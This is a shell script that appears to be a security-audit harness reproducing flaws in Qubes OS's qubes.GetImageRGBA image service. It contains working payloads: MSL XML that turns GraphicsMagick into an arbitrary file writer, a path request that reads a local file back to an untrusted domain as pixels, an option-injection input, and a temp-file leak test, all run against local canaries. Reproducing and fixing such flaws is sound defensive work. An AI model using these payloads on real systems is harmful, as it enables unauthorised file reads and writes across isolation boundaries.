#!/bin/sh
set -u

SCRIPT="<lanes>/qubeswave/trees/r44/qubes-core-agent-linux/qubes-rpc/qubes.GetImageRGBA"
TMPDIR="<lanes>/QUBES-HARNESS-BATCH2/work/tmp_09"
rm -rf "$TMPDIR"
mkdir -p "$TMPDIR"

echo "=== Q44-G-0152-01: qubes.GetImageRGBA GraphicsMagick coder/path/option/tmpfile harness ==="
gm version | head -n 1

BEFORE_ALL="$(ls /tmp/qimg-* 2>/dev/null | sort || true)"

echo "--- Vector 1: msl:- coder arbitrary file write during gm identify ---"
CANARY="$TMPDIR/msl_created_file.png"
rm -f "$CANARY"
{
    printf 'msl:-\n'
    printf '<?xml version="1.0" encoding="UTF-8"?>\n'
    printf '<image><read filename="xc:red"/><resize geometry="4x4!"/><write filename="%s"/></image>\n' "$CANARY"
} | sh "$SCRIPT" >"$TMPDIR/v1.out" 2>"$TMPDIR/v1.err"
V1_RC=$?
if [ -f "$CANARY" ]; then
    V1_INFO="$(wc -c < "$CANARY") bytes, $(gm identify -format '%w %h %m' "$CANARY")"
    V1_CREATED="YES ($V1_INFO)"
else
    V1_CREATED="NO"
fi
echo "[V1 msl:- write] rc=$V1_RC canary_created=$V1_CREATED"
[ -s "$TMPDIR/v1.err" ] && echo "[V1 stderr] $(head -n 2 "$TMPDIR/v1.err" | tr '\n' ' ')"

echo "--- Vector 1b: msl:- writing arbitrary text-format file (txt:) during gm identify ---"
SECRET_IMG="$TMPDIR/secret_private.png"
gm convert -size 6x6 xc:blue "$SECRET_IMG"
EXFIL_TXT="$TMPDIR/msl_arbitrary_text_write.txt"
rm -f "$EXFIL_TXT"
{
    printf 'msl:-\n'
    printf '<?xml version="1.0" encoding="UTF-8"?>\n'
    printf '<image><read filename="xc:red"/><write filename="txt:%s"/></image>\n' "$EXFIL_TXT"
} | sh "$SCRIPT" >"$TMPDIR/v1b.out" 2>"$TMPDIR/v1b.err"
V1B_RC=$?
if [ -f "$EXFIL_TXT" ]; then
    V1B_CREATED="YES ($(wc -c < "$EXFIL_TXT") bytes, first_line='$(head -n 1 "$EXFIL_TXT")')"
else
    V1B_CREATED="NO"
fi
echo "[V1b msl:- write txt: file] rc=$V1B_RC created=$V1B_CREATED"
[ -s "$TMPDIR/v1b.err" ] && echo "[V1b stderr] $(head -n 2 "$TMPDIR/v1b.err" | tr '\n' ' ')"

echo "--- Vector 2: unrestricted local readable path exfiltration as RGBA without dom0 caller check ---"
QREXEC_REMOTE_DOMAIN="untrusted-peer" sh -c 'printf "%s\n" "$1" | sh "$2"' _ "$SECRET_IMG" "$SCRIPT" >"$TMPDIR/v2.out" 2>"$TMPDIR/v2.err"
V2_RC=$?
V2_HDR="$(head -n 1 "$TMPDIR/v2.out" 2>/dev/null || true)"
V2_BYTES="$(wc -c < "$TMPDIR/v2.out")"
echo "[V2 local path exfil as untrusted-peer] rc=$V2_RC header='$V2_HDR' total_output_bytes=$V2_BYTES (expected 4 + 6*6*4 = 148)"

SECRET_TXT="$TMPDIR/secret.txt"
printf 'TOP_SECRET_CANARY_42\n' > "$SECRET_TXT"
QREXEC_REMOTE_DOMAIN="untrusted-peer" sh -c 'printf "%s\n" "$1" | sh "$2"' _ "$SECRET_TXT" "$SCRIPT" >"$TMPDIR/v2t.out" 2>"$TMPDIR/v2t.err"
V2T_RC=$?
echo "[V2b local .txt check (host gs availability)] rc=$V2T_RC stderr='$(head -n 2 "$TMPDIR/v2t.err" | tr '\n' ' ')'"

echo "--- Vector 3: missing -- option terminator (-verbose:-) ---"
{
    printf '%s\n' '-verbose:-'
    printf 'not an image\n'
} | sh "$SCRIPT" >"$TMPDIR/v3.out" 2>"$TMPDIR/v3.err"
V3_RC=$?
V3_ERR="$(head -n 2 "$TMPDIR/v3.err" | tr '\n' ' ')"
echo "[V3 option prefix -verbose:-] rc=$V3_RC stderr='$V3_ERR'"

echo "--- Vector 4: unbounded /tmp write and leaked /tmp/qimg-* on error (set -e without trap) ---"
BEFORE_V4="$(ls /tmp/qimg-* 2>/dev/null | sort || true)"
{
    printf 'boguscoder:-\n'
    head -c 65536 /dev/zero | tr '\0' 'Z'
} | sh "$SCRIPT" >"$TMPDIR/v4.out" 2>"$TMPDIR/v4.err"
V4_RC=$?
AFTER_V4="$(ls /tmp/qimg-* 2>/dev/null | sort || true)"
LEAKED_COUNT=0
for f in $AFTER_V4; do
    case " $BEFORE_V4 " in
        *" $f "*) ;;
        *)
            LEAKED_COUNT=$((LEAKED_COUNT + 1))
            echo "[V4 leaked tmpfile] $f size=$(wc -c < "$f") bytes"
            ;;
    esac
done
echo "[V4] rc=$V4_RC new_leaked_tmpfile_count=$LEAKED_COUNT"

for f in $(ls /tmp/qimg-* 2>/dev/null | sort || true); do
    case " $BEFORE_ALL " in
        *" $f "*) ;;
        *) rm -f "$f" ;;
    esac
done
rm -rf "$TMPDIR"

if [ "$V1_CREATED" != "NO" ] && [ "$V1B_CREATED" != "NO" ] && [ "$V2_RC" -eq 0 ] && [ "$V2_BYTES" -eq 148 ] && [ "$LEAKED_COUNT" -ge 1 ]; then
    echo "RESULT: REPRODUCED"
    exit 0
else
    echo "RESULT: PARTIAL_OR_FAILED"
    exit 1
fi
